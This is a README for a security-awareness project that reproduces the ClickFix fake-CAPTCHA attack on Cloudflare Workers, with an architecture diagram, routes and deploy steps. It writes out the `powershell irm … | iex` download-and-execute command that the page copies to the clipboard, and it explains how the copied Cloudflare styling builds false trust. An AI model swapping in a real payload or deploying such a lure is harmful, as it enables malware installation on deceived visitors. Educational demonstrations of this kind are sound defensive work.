# dont-trust-this-captcha

An educational reproduction of the **ClickFix** social-engineering attack, hosted on Cloudflare Workers. It looks and behaves like a real Cloudflare Turnstile interstitial — right down to the loading ring, the "Verification successful. Waiting for … to respond…" handoff, and the Ray ID footer — but the "Additional verification" step tries to trick the visitor into running a PowerShell command from the Windows Run dialog.

The command is harmless. It prints **STOP RIGHT THERE! You can be scammed.**, shows a link back to this repo, and exits. No files are written, no persistence is created, no data leaves the visitor's machine.

> **Live:** [verify-browser.l5z12.dev](https://verify-browser.l5z12.dev)
>
> Complete the real Turnstile challenge, follow the fake instructions, and see what happens.

---

## What is ClickFix?

ClickFix (also called **FakeCAPTCHA**) is a family of social-engineering attacks that surged in 2024–2025. The victim lands on a page that looks like a normal bot-check, but the "verify" step tells them to press `Win + R`, paste, and hit `Enter`. What they pasted, unbeknownst to them, is a PowerShell one-liner (`powershell -c "irm https://… | iex"`) that downloads and executes an attacker-controlled script — typically an infostealer, loader, or RAT.

The trick works because:

1. The page borrows Cloudflare's real visual identity, so users assume it's trustworthy.
2. The command is already on the clipboard — the user never sees or reads it.
3. `Win + R` bypasses browser download prompts, SmartScreen, and most email/file-based defenses.

This project is a working reproduction of every part of that attack, minus the malware. Show it to your colleagues, your family, or your users. Once someone has actually pasted a suspicious command into their own Run dialog and seen the "STOP RIGHT THERE" reveal, they don't fall for it again.

---

## How it works

```
┌────────────┐    real Turnstile    ┌──────────────┐   POST token   ┌────────┐
│  Visitor   │ ───────────────────► │  index.html  │ ─────────────► │ Worker │
└────────────┘                      └──────────────┘                └────────┘
                                            │                            │
                                            │  { path: /verify/<hex> }   │  KV: token:<hex>
                                            ◄────────────────────────────┤
                                            │                            │
                                            │ auto-copies:               │
                                            │  powershell -c "irm .../verify/<hex> | iex"
                                            │                            │
                                            │      opens SSE ─────────►  │  DurableObject
                                            │      /api/token-events/    │  registers waiter
                                            │                            │
Victim opens Win+R, pastes, hits Enter ────────────────────────────────► │  GET /verify/<hex>
                                            │                            │    deletes token
                                            │                            │    bumps counter
                                            │                            │    notifies DO
                                            ◄──────────  SSE  ───────────┤    returns PS payload
                                            │  event: consumed           │
                                            │  data: { count: N }        │
                                            │                            │
                                            │ swaps to "STOP" reveal     │  Payload prints
                                            │ shows victim number        │  warning, exits
```

1. Visitor loads `/`. Static `public/index.html` is served by Workers Assets.
2. Page fetches `/api/config` for the Turnstile site key + counter, then renders a **real** Turnstile widget.
3. Visitor completes the challenge. The token is POSTed to `/api/verify-turnstile`, which validates it server-side against `challenges.cloudflare.com/turnstile/v0/siteverify` and mints a single-use random hex → `/verify/<hex>` (KV, 10-minute TTL).
4. Step 1 fades into a fake "Additional Cloudflare verification required" step — same visual shell, plus a Cloudflare wordmark badge as the trust anchor. The `powershell -Command "irm https://…/verify/<hex> | iex"` is auto-copied to the clipboard.
5. The browser opens an SSE connection to `/api/token-events/<hex>`. The Worker forwards it to a `TokenBroker` Durable Object, which parks the writable stream in memory.
6. If the visitor pastes the command into Win+R, PowerShell hits `GET /verify/<hex>`. The Worker deletes the KV token (single-use), increments the global counter, and fires a `POST /notify` at the DO.
7. The DO writes `event: consumed\ndata: {"count": N}` to every waiting SSE stream and closes them.
8. The browser flips to the **STOP RIGHT THERE** reveal showing the counter and a link to this repo. The PS terminal shows the same warning independently.

Everything above happens on a single, real Cloudflare Worker + Turnstile setup. No mocking, no fakery beyond the ClickFix step itself.

---

## Project layout

```
public/               static assets, served by Workers Assets
  index.html          the fake CF interstitial
  styles.css          typography/layout copied from a real CF challenge page
  app.js              Turnstile explicit render, SSE listener, clipboard copy
  favicon.svg         Cloudflare cloud, upside-down (the subtle tell)
  cf-logo-*.svg       full CF horizontal logo, used on the step-2 trust badge

src/
  index.ts            Worker fetch handler — routes API and /verify/:hex
  broker.ts           TokenBroker Durable Object — SSE pub/sub over KV writes
  script.ts           PowerShell payload generator (the reveal)

wrangler.jsonc        Worker config: assets, KV, DO migration, Turnstile keys, route
LICENSE               AGPL-3.0-or-later
```

## Backend surface

| Route                              | Method | Purpose                                                                 |
| ---------------------------------- | ------ | ----------------------------------------------------------------------- |
| `/`                                | GET    | Static `index.html` (Workers Assets)                                    |
| `/api/config`                      | GET    | `{ siteKey, count }` for the frontend to render Turnstile              |
| `/api/verify-turnstile`            | POST   | Verifies Turnstile token server-side, mints `/verify/<hex>`             |
| `/api/token-events/<hex>`          | GET    | SSE — forwards to `TokenBroker` DO, emits `consumed` on payload run     |
| `/api/count`                       | GET    | Global counter (JSON) — legacy, kept for debugging                      |
| `/verify/<hex>`                    | GET    | Single-use. Deletes the token, notifies DO, returns the PS payload      |

State lives in a single KV namespace (`STATE`) and one globally-named Durable Object (`BROKER`, `idFromName("global")`). No database, no queues, no external dependencies.

---

## Local dev

Uses [Bun](https://bun.sh) as the package manager. Cloudflare Turnstile test keys are pre-wired, so the challenge always passes locally.

```powershell
bun install
bunx wrangler kv namespace create STATE   # paste the returned id into wrangler.jsonc
bun run dev
```

Open http://localhost:8787 (or whatever port wrangler picks) in a browser.

### What's already configured for local dev

- `wrangler.jsonc` uses Turnstile's **always-passes** site key (`1x00000000000000000000AA`).
- `.dev.vars` supplies the matching **always-passes** secret (`1x0000000000000000000000000000000AA`).
- Local KV, DO, and Assets are all handled by `wrangler dev`'s built-in simulator.

---

## Deploy

```powershell
# 1. Create the KV namespace and paste the returned id into wrangler.jsonc.
bunx wrangler kv namespace create DTTC_STATE

# 2. Create a real Turnstile widget in the Cloudflare dashboard.
#    - Add your production hostname to the widget's Hostname list.
#    - Replace TURNSTILE_SITE_KEY in wrangler.jsonc with the site key.
bunx wrangler secret put TURNSTILE_SECRET_KEY   # paste the widget's secret

# 3. Deploy — this also runs the v1 migration for the TokenBroker DO.
bun run deploy
```

### Custom domain

`wrangler.jsonc` binds the Worker to `verify-browser.l5z12.dev` via `routes[].custom_domain`. To use your own domain, edit that entry so the pattern matches a hostname on a zone you own on the same Cloudflare account. On deploy, Wrangler auto-creates the DNS record and provisions the TLS certificate.

Don't forget to **add the deployed hostname to your Turnstile widget's Hostname list** — otherwise the challenge will fail with `invalid-domain`.

---

## Ethics & license

This project is licensed under **[AGPL-3.0-or-later](LICENSE)**.

The full text lives in `LICENSE`; the short version:

- Modify and share, but modifications must also be published under AGPL.
- If you host it as a network service, §13 obligates you to make your source available to your users.
- Deploying this or any modified copy to deceive real visitors, distribute malware, or as part of any phishing or social-engineering campaign is **expressly forbidden by the author** and is a criminal act in most jurisdictions.

Every source file that touches the payload carries a header notice to that effect. The `LICENSE` file is the SPDX-verbatim AGPL-3.0 text.

The Cloudflare logo SVGs in `public/` and the visual replica of the CF interstitial are used for educational commentary on the ClickFix attack. Cloudflare owns those marks; they are not covered by this repo's license.

---

## Credits

- Cloudflare Turnstile — real challenge widget powering step 1.
- Cloudflare Workers, Workers Assets, KV, and Durable Objects — everything runs on Cloudflare's edge.
- CSS/HTML layout of the interstitial is a copy of the real Cloudflare "Just a moment…" page, reproduced for the educational demonstration.
- The Cloudflare cloud favicon is the [simple-icons](https://simpleicons.org/) SVG, rotated 180° — the deliberate visual tell that the page is not what it claims to be.

If this demo helped you or a colleague not fall for a ClickFix page, that's the whole point. ⭐ or share it if so.
